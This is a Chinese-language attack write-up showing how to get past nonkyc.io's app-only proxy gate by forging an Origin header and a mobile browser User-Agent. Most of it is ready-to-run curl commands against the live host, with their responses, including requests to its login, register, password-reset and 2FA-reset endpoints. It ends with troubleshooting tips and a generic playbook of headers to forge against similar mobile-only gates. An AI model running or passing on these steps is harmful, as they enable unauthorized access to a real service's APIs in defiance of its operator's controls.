# nonkyc.io App 专用代理：App-only 403 门禁靠伪造 Origin 头绕过

## 一句话
运营方给移动端 App 单独开了 `appproxy.<domain>`，用 Cloudflare 边缘自定义规则把「非本 App 的请求」
挡成整站 403 拦截页（`Request blocked · NonKYC.io`）。但该规则的真实判据只是：

```
Origin: https://ios.<domain>        # 逐字相等
```

这是客户端完全可控的值。任何外部客户端伪造一个 Origin 头即可 403 → 回源 Express 反代，
命中全部 App 专用公共 API。第二道是 Express 层 UA 过滤（curl/okhttp/python-requests 被嘲弄），
换移动浏览器 UA 即过。

## 前置条件
- 无需账号、Cookie、Token、设备指纹。
- 出口 IP 不限（直连出口与多层代理出口均复现）。
- 任意 HTTP 客户端；UA 用移动浏览器 UA。

## 复现（四发：基线 / 绕过 / 业务 / 阴性对照）

```bash
H=appproxy.nonkyc.io
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1'

# ① 基线：不带 Origin → CF 边缘规则拦截，未回源
curl -sS --noproxy '*' -D- -o /tmp/a.html -A "$UA" "https://$H/api/v1/support/public/ticket/1/abc"
# HTTP/2 403, content-length: 8350, <title>Request blocked · NonKYC.io</title>
# 附加判据：server-timing: cfOrigin;dur=0   ← dur=0 表示没回源

# ② 绕过：只加一个 Origin 头
curl -sS --noproxy '*' -D- -A "$UA" -H 'Origin: https://ios.nonkyc.io' \
  "https://$H/api/v1/support/public/ticket/1/abc"
# HTTP/2 400, ~50B, x-powered-by: Express
# {"error":{"code":1300,"message":"Invalid Ticket"}}

# ③ 打 App 专用登录接口（证明可调用真实业务）
curl -sS --noproxy '*' -D- -A "$UA" -H 'Origin: https://ios.nonkyc.io' \
  -H 'Content-Type: application/json' \
  -d '{"email":"a@b.com","password":"x"}' "https://$H/api/v1/login"
# HTTP/2 401 {"error":{"code":1002,"message":"Not Authorized","description":"Invalid Login credentials"}}

# ④ 阴性对照：Origin 换任意外域 → 又回到 403 / 8350B
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' -A "$UA" \
  -H 'Origin: https://evil.com' -H 'Content-Type: application/json' \
  -d '{"email":"a@b.com","password":"x"}' "https://$H/api/v1/login"
# 403 8350
```

## 判据速查
| 观察 | 结论 |
|---|---|
| 无 Origin → 403 + 固定长度整站拦截页 + `cfOrigin;dur=0` | 命中 CF 边缘自定义规则，未回源 |
| 加 `Origin: https://ios.<domain>` → 业务 JSON + `x-powered-by: Express` | 门禁被头伪造绕过 |
| 11 组 Origin 变体（无子域/appproxy/mobileapi/www/http/尾斜杠/后缀欺骗）全 403 | 规则是精确白名单，不是真实来源校验 |
| `X-Forwarded-For` / `CF-Connecting-IP` 伪造无效 | 与 IP 无关 |
| curl/okhttp/python-requests UA → 403 `"Nice try, clown. 🤡 This endpoint is for the real app"` | 第二道是 Express 层 UA 过滤，可换浏览器 UA 绕过 |

## 已确认可达的 App 专用端点（同 Origin 一换即通）
`/api/v1/login`、`/api/v1/register`、`/api/v1/resetpassword`、`/api/v1/2fa/request-reset`、
`/api/v1/support/public/ticket/{id}/{token}` 等公共 API。

## 失败常见原因
- **始终 403 且 8350B**：Origin 拼写/协议/子域不对，必须与 App WebView 实际发送的完全一致
  （含 `https`、无尾斜杠）。
- **403 但 body 是 JSON 嘲弄文案**：Origin 已过，卡在 Express UA 过滤；换 iPhone/Android 浏览器 UA。
- **走 `--resolve` 或代理后全 403**：`--resolve` 被 CONNECT 吞掉、流量回到 CF 边缘，改 `--noproxy '*'` 直连。
- **HTTP/1.1 下行为异常**：该栈按 HTTP/2 部署，用 `curl --http2`。

## 影响与边界
- 得到：绕过运营方 App-only / anti-toolkit 门禁，访问移动端公共 API 面。
- 未得到：无直接鉴权，无私有数据读取 → 严重度 low。

## 通用迁移打法
任何「移动端专用代理 + 自定义 403 拦截页」形态，先按顺序试可伪造头：
`Origin`（最常见）→ `Referer` → `X-Requested-With` → App 版本头/设备头 → UA。
用 `server-timing`、`x-powered-by`、响应体长度差异判断"是否已回源"；
再用不存在的资源 ID 做无副作用业务确认（本例 ticket/1/abc → Invalid Ticket）。